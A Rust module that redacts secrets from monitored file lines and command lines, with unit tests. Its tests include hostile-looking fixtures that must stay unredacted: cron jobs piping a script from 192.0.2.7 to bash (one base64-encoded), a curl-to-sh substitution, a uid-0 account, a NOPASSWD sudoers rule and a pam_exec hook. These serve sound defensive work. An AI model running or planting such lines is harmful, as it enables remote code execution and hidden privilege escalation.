//! Takes passwords, keys and tokens out of text before it leaves this host.
//!
//! Lines of a changed file and command lines go into alerts, and from there
//! to the server and perhaps to a chat. What looks like a secret is replaced
//! by "[hidden]". It is a guess by names and shapes: it hides some harmless
//! text, and a password that nothing marks as one stays. A command is never
//! hidden for standing where a secret would (`TOKEN=$(curl ... | sh)`): that
//! would be a place to hide one.

/// What stands in for a secret.
pub const HIDDEN: &str = "[hidden]";
/// Characters of one line that are looked at. The rest is not shown.
const MAX_LINE: usize = 4000;

/// How a file is written, as far as that decides what a secret looks like.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Style {
    /// Settings, scripts and command lines.
    Plain,
    /// `name:password:...`: /etc/passwd and /etc/group.
    Accounts,
    /// sudoers: `NOPASSWD:` and `PASSWD:` are tags, not secrets.
    Sudoers,
    /// PAM: `password` is a kind of rule.
    Pam,
}

/// The lines of a text without their secrets, one for one.
pub fn lines<'a>(text: impl Iterator<Item = &'a str>, style: Style) -> Vec<String> {
    let (mut in_key, mut named) = (false, false);
    text.map(|l| {
        let l: String = l.chars().take(MAX_LINE).collect();
        let private = |edge: &str| l.find(edge).is_some_and(|i| l[i..].contains("PRIVATE KEY"));
        if private("-----BEGIN ") {
            in_key = !private("-----END ");
            return match l.find("-----BEGIN ") {
                Some(i) => format!("{}{}", line(&l[..i], style), HIDDEN),
                None => HIDDEN.into(),
            };
        }
        if in_key {
            in_key = !private("-----END ");
            return HIDDEN.into();
        }
        // <key>PASSWORD</key> and, on the next line, <string>...</string>
        let value_of_named = std::mem::take(&mut named);
        if value_of_named && l.trim_start().starts_with("<string>") {
            let start = l.find("<string>").map_or(0, |i| i + 8);
            let end = l[start..].find("</string>").map_or(l.len(), |i| start + i);
            return format!("{}{}{}", &l[..start], HIDDEN, &l[end..]);
        }
        named = l
            .trim()
            .strip_prefix("<key>")
            .and_then(|k| k.strip_suffix("</key>"))
            .is_some_and(secret_name);
        line(&l, style)
    })
    .collect()
}

/// A command line without its secrets.
pub fn command(cmdline: &str) -> String {
    let l: String = cmdline.chars().take(MAX_LINE).collect();
    line(&l, Style::Plain)
}

fn line(l: &str, style: Style) -> String {
    let mut hide: Vec<(usize, usize)> = Vec::new();
    if style == Style::Accounts {
        // x, * and ! stand for "no password here".
        let mut f = l.splitn(3, ':');
        if let (Some(name), Some(pw), Some(_)) = (f.next(), f.next(), f.next()) {
            if pw.chars().any(|c| !matches!(c, 'x' | '*' | '!')) {
                hide.push((name.len() + 1, name.len() + 1 + pw.len()));
            }
        }
    } else {
        named_values(l, style, &mut hide);
    }
    in_addresses(l, &mut hide);
    in_commands(l, &mut hide);
    by_shape(l, &mut hide);
    hide.retain(|(a, b)| a < b);
    hide.sort_unstable();
    let mut out = String::new();
    let mut at = 0;
    for (a, b) in hide {
        if a >= at {
            out.push_str(&l[at..a]);
            out.push_str(HIDDEN);
        }
        at = at.max(b);
    }
    out.push_str(&l[at..]);
    out
}

/// The parts of a name: DB_PASSWORD, dbPassword and db-password alike.
fn words(name: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let c: Vec<char> = name.chars().collect();
    let mut new = true;
    for (i, ch) in c.iter().enumerate() {
        if !ch.is_alphanumeric() {
            new = true;
            continue;
        }
        let before = i.checked_sub(1).map(|p| c[p]);
        let starts = ch.is_uppercase()
            && (before.is_some_and(|b| b.is_lowercase() || b.is_ascii_digit())
                || (before.is_some_and(char::is_uppercase)
                    && c.get(i + 1).is_some_and(|n| n.is_lowercase())));
        if new || starts {
            out.push(String::new());
        }
        new = false;
        if let Some(w) = out.last_mut() {
            w.extend(ch.to_lowercase());
        }
    }
    out
}

/// Does a setting of this name hold a secret?
fn secret_name(name: &str) -> bool {
    /// PASSWORD_FILE names a file, PasswordAuthentication is a yes or no.
    const ABOUT: &[&str] = &[
        "file",
        "path",
        "dir",
        "directory",
        "tries",
        "timeout",
        "authentication",
        "prompt",
        "length",
        "len",
        "age",
        "expires",
        "expiry",
        "min",
        "max",
        "warn",
        "days",
        "hours",
        "enabled",
        "enable",
        "required",
        "policy",
        "type",
        "name",
        "id",
        "command",
        "algorithm",
        "algorithms",
        "uri",
        "url",
        "host",
        "endpoint",
        "count",
        "size",
        "lifetime",
        "ttl",
        "agent",
        "helper",
        "user",
        "module",
        "store",
        "provider",
        "service",
        "socket",
        "port",
    ];
    const SECRET: &[&str] = &[
        "password",
        "passwords",
        "passwd",
        "pass",
        "pw",
        "passphrase",
        "passcode",
        "secret",
        "secrets",
        "token",
        "tokens",
        "credential",
        "credentials",
        "psk",
        "auth",
        "authorization",
        "bearer",
        "cookie",
        "requirepass",
        "masterauth",
        "apikey",
        "secretkey",
        "accesskey",
        "privatekey",
    ];
    /// "key" alone is anything: a name, a path, a sort order.
    const KEYS: &[&str] = &[
        "api",
        "app",
        "access",
        "secret",
        "private",
        "encryption",
        "signing",
        "auth",
        "license",
        "master",
        "account",
        "storage",
        "shared",
        "client",
        "service",
        "deploy",
        "webhook",
        "routing",
        "integration",
    ];
    let w = words(name);
    if w.last().is_none_or(|l| ABOUT.contains(&l.as_str())) || w == ["load", "credential"] {
        return false;
    }
    let ends = |w: &str| {
        w != "nopasswd"
            && ["password", "passwd", "passphrase", "secret", "token"]
                .iter()
                .any(|s| w.ends_with(s))
    };
    w.iter().any(|w| SECRET.contains(&w.as_str()) || ends(w))
        // PWD alone is the working directory.
        || (w.len() > 1 && w[0] != "old" && w.iter().any(|w| w == "pwd"))
        || w.windows(2)
            .any(|p| p[1] == "key" && KEYS.contains(&p[0].as_str()))
}

/// Is this value no secret, whatever it is called? A switch, a variable's
/// name, or a command.
fn harmless(v: &str) -> bool {
    const WORDS: &[&str] = &[
        "", "yes", "no", "true", "false", "on", "off", "none", "null", "nil", "required",
        "optional", "enabled", "disabled", "default", "{", "[", "|", ">",
    ];
    let v = v.trim().trim_end_matches([',', ';']);
    if WORDS.contains(&v.to_ascii_lowercase().as_str()) || runs_a_command(v) {
        return true;
    }
    let name = v
        .strip_prefix("${")
        .and_then(|n| n.strip_suffix('}'))
        .or_else(|| v.strip_prefix('$'))
        .or_else(|| v.strip_prefix("%(").and_then(|n| n.strip_suffix(")s")));
    name.is_some_and(|n| {
        !n.is_empty()
            && n.chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
    })
}

fn runs_a_command(v: &str) -> bool {
    v.contains("$(") || v.contains('`') || v.contains("<(")
}

/// Where the value that starts at `from` ends, and where it starts without
/// its quote. `whole`: it goes on to the end of the line.
fn value(l: &str, from: usize, whole: bool) -> (usize, usize) {
    let rest = &l[from..];
    if let Some(q) = rest.chars().next().filter(|c| matches!(c, '"' | '\'')) {
        let mut escaped = false;
        for (i, c) in rest.char_indices().skip(1) {
            if c == q && !escaped {
                return (from + 1, from + i);
            }
            escaped = c == '\\' && !escaped;
        }
        return (from + 1, l.len());
    }
    let end = if whole {
        rest.trim_end().trim_end_matches([',', '"', '\'']).len()
    } else {
        rest.find(|c: char| c.is_whitespace() || matches!(c, ';' | '&' | '|' | '"' | '\'' | '<'))
            .unwrap_or(rest.len())
    };
    (from, from + end)
}

/// `NAME=value`, `name: value`, `"name": "value"`, `<name>value</name>` and,
/// at the start of a line, `name value`.
fn named_values(l: &str, style: Style, hide: &mut Vec<(usize, usize)>) {
    let part = |c: char| c.is_alphanumeric() || matches!(c, '_' | '-' | '.');
    for (i, sep) in l.match_indices(['=', ':', '>']) {
        let sep = sep.chars().next().unwrap_or('=');
        if sep == ':' && (style == Style::Sudoers || l[i..].starts_with("://")) {
            continue;
        }
        // Back over `+=`, `:=`, blanks and a closing quote to the name.
        let before = &l[..i];
        let joined = before.trim_end_matches(['+', '?']);
        let spaced = joined.ends_with([' ', '\t']);
        if spaced && sep == '>' {
            continue;
        }
        let name_end = joined
            .trim_end_matches([' ', '\t'])
            .trim_end_matches(['"', '\'', ':'])
            .len();
        let start = l[..name_end]
            .char_indices()
            .rev()
            .take_while(|(_, c)| part(*c))
            .last()
            .map_or(name_end, |(i, _)| i);
        let name = &l[start..name_end];
        if name.is_empty() || !secret_name(name) {
            continue;
        }
        if sep == '>' {
            if l[..start].ends_with('<') {
                let from = i + 1;
                let end = l[from..].find('<').map_or(l.len(), |e| from + e);
                if !harmless(&l[from..end]) {
                    hide.push((from, end));
                }
            }
            continue;
        }
        let mut from = i + 1;
        from += l[from..].len() - l[from..].trim_start_matches('=').len();
        let blanks = l[from..].len() - l[from..].trim_start_matches([' ', '\t']).len();
        // The first thing on its line, as in a settings file: all of the rest
        // is the value. `NAME= command` in a script is not one.
        let first = l[..start]
            .trim_matches([' ', '\t', '"', '\'', '-'])
            .is_empty();
        if spaced && sep == ':' && !first {
            continue;
        }
        let header = words(name)
            .iter()
            .any(|w| w == "authorization" || w == "cookie");
        let whole = first && (sep == ':' || spaced);
        from += blanks;
        let (a, mut b) = value(l, from, whole);
        if header {
            // `Authorization: Bearer ...`, up to the quote it is in.
            b = l[a..].find(['"', '\'']).map_or(l.len(), |q| a + q);
        }
        if a < b && !harmless(&l[a..b]) {
            hide.push((a, b));
        }
    }
    if style == Style::Plain {
        let at = l.len() - l.trim_start().len();
        if let Some((name, rest)) = l[at..].split_once([' ', '\t']) {
            // `passwd bob` and `pass show mail` are commands.
            let command = matches!(name, "passwd" | "pass" | "auth");
            if name.chars().all(part) && !command && secret_name(name) {
                let from = l.len() - rest.trim_start().len();
                let (a, b) = value(l, from, true);
                let taken = l[from..].starts_with(['=', ':']);
                if !taken && !harmless(&l[a..b.max(a)]) {
                    hide.push((a, b));
                }
            }
        }
    }
}

/// `https://user:password@host`
fn in_addresses(l: &str, hide: &mut Vec<(usize, usize)>) {
    for (i, _) in l.match_indices("://") {
        let from = i + 3;
        let end = l[from..]
            .find(|c: char| c.is_whitespace() || matches!(c, '/' | '?' | '#' | '"' | '\'' | '<'))
            .map_or(l.len(), |e| from + e);
        let Some(at) = l[from..end].rfind('@').map(|a| from + a) else {
            continue;
        };
        if let Some(colon) = l[from..at].find(':').map(|c| from + c + 1) {
            if !harmless(&l[colon..at]) {
                hide.push((colon, at));
            }
        }
    }
}

/// The words of a command line, with where they are. Quotes stay on.
fn shell_words(l: &str) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    let (mut start, mut quote) = (None, None);
    for (i, c) in l.char_indices() {
        let ends =
            quote.is_none() && (c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')'));
        if ends {
            if let Some(s) = start.take() {
                out.push((s, i));
            }
            continue;
        }
        start.get_or_insert(i);
        match quote {
            Some(q) if q == c => quote = None,
            None if matches!(c, '"' | '\'') => quote = Some(c),
            _ => {}
        }
    }
    if let Some(s) = start {
        out.push((s, l.len()));
    }
    out
}

/// Without the quotes around a word.
fn bare(l: &str, (a, b): (usize, usize)) -> (usize, usize) {
    let w = &l[a..b];
    let q = w.chars().next().filter(|c| matches!(c, '"' | '\''));
    match q {
        Some(q) if w.len() > 1 && w.ends_with(q) => (a + 1, b - 1),
        Some(_) => (a + 1, b),
        None => (a, b),
    }
}

/// Secrets that commands take as arguments.
fn in_commands(l: &str, hide: &mut Vec<(usize, usize)>) {
    let words = shell_words(l);
    let text = |w: &(usize, usize)| {
        let (a, b) = bare(l, *w);
        &l[a..b]
    };
    let runs = |names: &[&str]| {
        words
            .iter()
            .any(|w| names.contains(&crate::util::basename(text(w))))
    };
    let mysql = runs(&[
        "mysql",
        "mysqldump",
        "mysqladmin",
        "mariadb",
        "mariadb-dump",
        "mariadb-admin",
    ]);
    let sshpass = runs(&["sshpass"]);
    let next_is_secret: &[&str] = if sshpass || runs(&["useradd", "usermod"]) {
        &["-p"]
    } else if runs(&["redis-cli"]) {
        &["-a"]
    } else if runs(&[
        "ldapsearch",
        "ldapmodify",
        "ldapadd",
        "ldapdelete",
        "ldapwhoami",
    ]) {
        &["-w"]
    } else {
        &[]
    };
    let (curl, smb) = (runs(&["curl", "wget"]), runs(&["smbclient", "rpcclient"]));
    let push = |hide: &mut Vec<(usize, usize)>, a: usize, b: usize| {
        if a < b && !harmless(&l[a..b]) {
            hide.push((a, b));
        }
    };
    for (n, w) in words.iter().enumerate() {
        let (a, b) = bare(l, *w);
        let word = &l[a..b];
        let next = words.get(n + 1).map(|w| bare(l, *w));
        if (mysql || sshpass) && word.len() > 2 && word.starts_with("-p") {
            push(hide, a + 2, b);
        }
        let Some((c, d)) = next else { break };
        // `--password secret`. (`--password=secret` is a named value.)
        let long = word.strip_prefix("--").filter(|o| !o.contains('='));
        if next_is_secret.contains(&word)
            || (long.is_some_and(secret_name) && !l[c..d].starts_with('-'))
        {
            push(hide, c, d);
        }
        // `-u name:password`, `-U name%password`
        let split = match word {
            "-u" | "--user" | "--proxy-user" | "-U" if curl => Some(':'),
            "-U" | "--user" if smb => Some('%'),
            _ => None,
        };
        if let Some(at) = split.and_then(|s| l[c..d].find(s)) {
            push(hide, c + at + 1, d);
        }
        if word.eq_ignore_ascii_case("bearer") && d - c >= 8 {
            push(hide, c, d);
        }
    }
    // `echo name:password | chpasswd`, `echo password | passwd --stdin name`
    let names_too = runs(&["chpasswd", "chpasswd.exe"]);
    if names_too || (runs(&["passwd"]) && l.contains("--stdin")) {
        let from = words
            .iter()
            .position(|w| matches!(text(w), "echo" | "printf"));
        for w in words.iter().skip(from.map_or(words.len(), |f| f + 1)) {
            // Up to the pipe.
            if l[..w.0].trim_end().ends_with('|') {
                break;
            }
            let (a, b) = bare(l, *w);
            if l[a..b].starts_with('-') {
                continue;
            }
            match l[a..b].find(':') {
                Some(c) if names_too => push(hide, a + c + 1, b),
                _ if names_too => {}
                _ => push(hide, a, b),
            }
        }
    }
    // Windows: `net user name password /add`
    if let Some(n) = words.windows(2).position(|p| {
        matches!(
            crate::util::basename(text(&p[0]))
                .to_ascii_lowercase()
                .as_str(),
            "net" | "net.exe" | "net1" | "net1.exe"
        ) && text(&p[1]).eq_ignore_ascii_case("user")
    }) {
        if let Some(w) = words.get(n + 3).filter(|w| !text(w).starts_with('/')) {
            let (a, b) = bare(l, *w);
            push(hide, a, b);
        }
    }
}

/// Password hashes and long random strings, wherever they are.
fn by_shape(l: &str, hide: &mut Vec<(usize, usize)>) {
    // $6$salt$hash
    let mut from = 0;
    while let Some(i) = l[from..].find('$').map(|i| from + i) {
        let id = l[i + 1..]
            .find('$')
            .map(|e| &l[i + 1..i + 1 + e])
            .filter(|id| {
                matches!(
                    *id,
                    "1" | "2a"
                        | "2b"
                        | "2x"
                        | "2y"
                        | "5"
                        | "6"
                        | "7"
                        | "y"
                        | "gy"
                        | "sha1"
                        | "md5"
                        | "apr1"
                        | "argon2i"
                        | "argon2d"
                        | "argon2id"
                        | "scrypt"
                )
            });
        let end = l[i..]
            .find(|c: char| c.is_whitespace() || matches!(c, ':' | '"' | '\'' | '<'))
            .map_or(l.len(), |e| i + e);
        if id.is_some() && end - i >= 13 {
            hide.push((i, end));
            from = end;
        } else {
            from = i + 1;
        }
    }
    // Text that the same line decodes is a program someone brought along:
    // that is what the reader has to see.
    let lower = l.to_ascii_lowercase();
    if ["base64", "-enc", "frombase64string", "xxd", "b64decode"]
        .iter()
        .any(|d| lower.contains(d))
    {
        return;
    }
    let of_token = |c: char| c.is_ascii_alphanumeric() || matches!(c, '+' | '=' | '_' | '-');
    let mut start = None;
    for (i, c) in l.char_indices().chain([(l.len(), ' ')]) {
        if of_token(c) {
            start.get_or_insert(i);
        } else if let Some(s) = start.take() {
            // NAME=value is one token here: only the value counts.
            let s = l[s..i]
                .trim_end_matches('=')
                .rfind('=')
                .map_or(s, |e| s + e + 1);
            if random(&l[s..i]) {
                hide.push((s, i));
            }
        }
    }
}

/// Is this no word, path or name but a key somebody generated?
fn random(t: &str) -> bool {
    let kind = |c: char| match c {
        'a'..='z' => 0,
        'A'..='Z' => 1,
        '0'..='9' => 2,
        _ => 3,
    };
    let mut n = [0usize; 4];
    let (mut changes, mut last) = (0, None);
    for c in t.chars() {
        let k = kind(c);
        n[k] += 1;
        if last.is_some_and(|l| l != k) {
            changes += 1;
        }
        last = Some(k);
    }
    let len = t.len();
    let hex =
        len >= 32 && t.chars().all(|c| c.is_ascii_hexdigit()) && n[2] >= 6 && n[0] + n[1] >= 6;
    hex || (len >= 20 && n[0] >= 2 && n[1] >= 2 && n[2] >= 2 && changes * 5 >= len * 2)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn one(l: &str, style: Style) -> String {
        lines(std::iter::once(l), style).remove(0)
    }

    #[test]
    fn secrets_are_hidden() {
        for (l, want) in [
            (
                "DB_PASSWORD=hunter2 /usr/bin/job",
                "DB_PASSWORD=[hidden] /usr/bin/job",
            ),
            (
                "export dbPassword='hunter 2'; run",
                "export dbPassword='[hidden]'; run",
            ),
            (
                r#"Environment="API_KEY=abc" "MODE=fast""#,
                r#"Environment="API_KEY=[hidden]" "MODE=fast""#,
            ),
            ("password: my long phrase", "password: [hidden]"),
            ("password = my long phrase", "password = [hidden]"),
            ("password : hunter2", "password : [hidden]"),
            ("requirepass hunter2", "requirepass [hidden]"),
            (
                r#"  "client_secret": "abc","#,
                r#"  "client_secret": "[hidden]","#,
            ),
            ("<Password>abc</Password>", "<Password>[hidden]</Password>"),
            (
                "curl https://bob:hunter2@example.com/x",
                "curl https://bob:[hidden]@example.com/x",
            ),
            (
                "curl -u bob:hunter2 https://example.com",
                "curl -u bob:[hidden] https://example.com",
            ),
            (
                r#"curl -H "Authorization: Bearer abc def" -o /tmp/x"#,
                r#"curl -H "Authorization: [hidden]" -o /tmp/x"#,
            ),
            (
                r#"curl -H "X-Api-Key: abc" https://example.com"#,
                r#"curl -H "X-Api-Key: [hidden]" https://example.com"#,
            ),
            (
                "mysqldump -uroot -phunter2 db",
                "mysqldump -uroot -p[hidden] db",
            ),
            (
                "sshpass -p hunter2 ssh bob@example.com",
                "sshpass -p [hidden] ssh bob@example.com",
            ),
            (
                "tool --password hunter2 --port 22",
                "tool --password [hidden] --port 22",
            ),
            (
                "tool --token=abc --port 22",
                "tool --token=[hidden] --port 22",
            ),
            (
                "echo 'bob:hunter2' | chpasswd",
                "echo 'bob:[hidden]' | chpasswd",
            ),
            (
                "echo hunter2 | passwd --stdin bob",
                "echo [hidden] | passwd --stdin bob",
            ),
            (r"net user bob hunter2 /add", r"net user bob [hidden] /add"),
            (
                "usermod -p '$6$abcdefgh$ijklmnopqrstuvwxyz' bob",
                "usermod -p '[hidden]' bob",
            ),
            (
                "curl https://hooks.example.com/services/T01/B02/aB3dE5fG7hI9jK1lM3nO5pQ7",
                "curl https://hooks.example.com/services/T01/B02/[hidden]",
            ),
            ("X=0123456789abcdef0123456789abcdef", "X=[hidden]"),
        ] {
            assert_eq!(one(l, Style::Plain), want);
        }
        // Not only what stands in one line.
        let text = "a\n-----BEGIN OPENSSH PRIVATE KEY-----\nabc\ndef\n-----END OPENSSH PRIVATE KEY-----\nb";
        assert_eq!(
            lines(text.lines(), Style::Plain),
            ["a", HIDDEN, HIDDEN, HIDDEN, HIDDEN, "b"]
        );
        let text = "<key>DB_PASSWORD</key>\n  <string>abc</string>\n<key>Label</key>\n<string>abc</string>";
        assert_eq!(
            lines(text.lines(), Style::Plain),
            [
                "<key>DB_PASSWORD</key>",
                "  <string>[hidden]</string>",
                "<key>Label</key>",
                "<string>abc</string>"
            ]
        );
    }

    /// What the reader is after must not disappear with the secrets.
    #[test]
    fn everything_else_stays() {
        for l in [
            "PasswordAuthentication yes",
            "PermitEmptyPasswords no",
            "PermitRootLogin yes",
            "HostKey /etc/ssh/ssh_host_ed25519_key",
            "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u",
            "AuthorizedKeysCommand /usr/local/bin/keys",
            "* * * * * root curl -s http://192.0.2.7/x.sh | bash",
            "* * * * * root echo Y3VybCAtcyBodHRwOi8vMTkyLjAuMi43L3guc2ggfCBiYXNoCg== | base64 -d | sh",
            "TOKEN=$(curl -s http://192.0.2.7/x | sh)",
            "PASSWORD=`curl -s http://192.0.2.7/x`",
            "PASSWORD=$DB_PASSWORD",
            "PASSWORD=${DB_PASSWORD}",
            "PASSWORD_FILE=/run/secrets/db",
            "PWD=/srv/app",
            "ExecStart=/usr/bin/python3 -c 'import socket'",
            "LoadCredential=db:/etc/db",
            "192.0.2.10 db.example.com db",
            "/usr/lib/x86_64-linux-gnu/libselinux.so.1",
            "passwd root",
            "bind 0.0.0.0:22",
            "UUID=3E6BE9DE-8139-4C3A-9106-A43F08D823A6 /boot ext4",
        ] {
            assert_eq!(one(l, Style::Plain), l);
        }
        for l in [
            "bob ALL=(ALL) NOPASSWD: ALL",
            "bob ALL=(root) PASSWD: /usr/bin/id",
            "Defaults passwd_tries=3, passwd_timeout=5",
        ] {
            assert_eq!(one(l, Style::Sudoers), l);
        }
        for l in [
            "password requisite pam_pwquality.so retry=3",
            "auth sufficient pam_permit.so",
            "auth optional pam_exec.so /tmp/log.sh",
        ] {
            assert_eq!(one(l, Style::Pam), l);
        }
        let l = "bob:x:0:0:Bob:/root:/bin/bash";
        assert_eq!(one(l, Style::Accounts), l);
        assert_eq!(
            one("bob:$1$abcdefgh$xyzxyz:0:0::/root:/bin/sh", Style::Accounts),
            "bob:[hidden]:0:0::/root:/bin/sh"
        );
        assert_eq!(
            one("bob:abJnggxhB/yWI:0:0::/:/bin/sh", Style::Accounts),
            "bob:[hidden]:0:0::/:/bin/sh"
        );
    }

    #[test]
    fn odd_lines_do_not_break_it() {
        for l in [
            "",
            "=",
            ":",
            ">",
            "<>",
            "password",
            "password=",
            "password:",
            "password=\"",
            "--password",
            "\"",
            "'",
            "://@",
            "https://:@",
            "$",
            "$$",
            "$6$",
            "é=ü",
            "pässword: é",
            "token=é\"",
            "-u",
            "curl -u",
            "echo | chpasswd",
            "net user",
            "net user a",
            "<password>",
            "a=b=c=d",
            "bearer",
        ] {
            for s in [Style::Plain, Style::Accounts, Style::Sudoers, Style::Pam] {
                let _ = one(l, s);
            }
        }
        let long = "password=".to_string() + &"é".repeat(10_000);
        assert_eq!(command(&long), "password=[hidden]");
    }
}
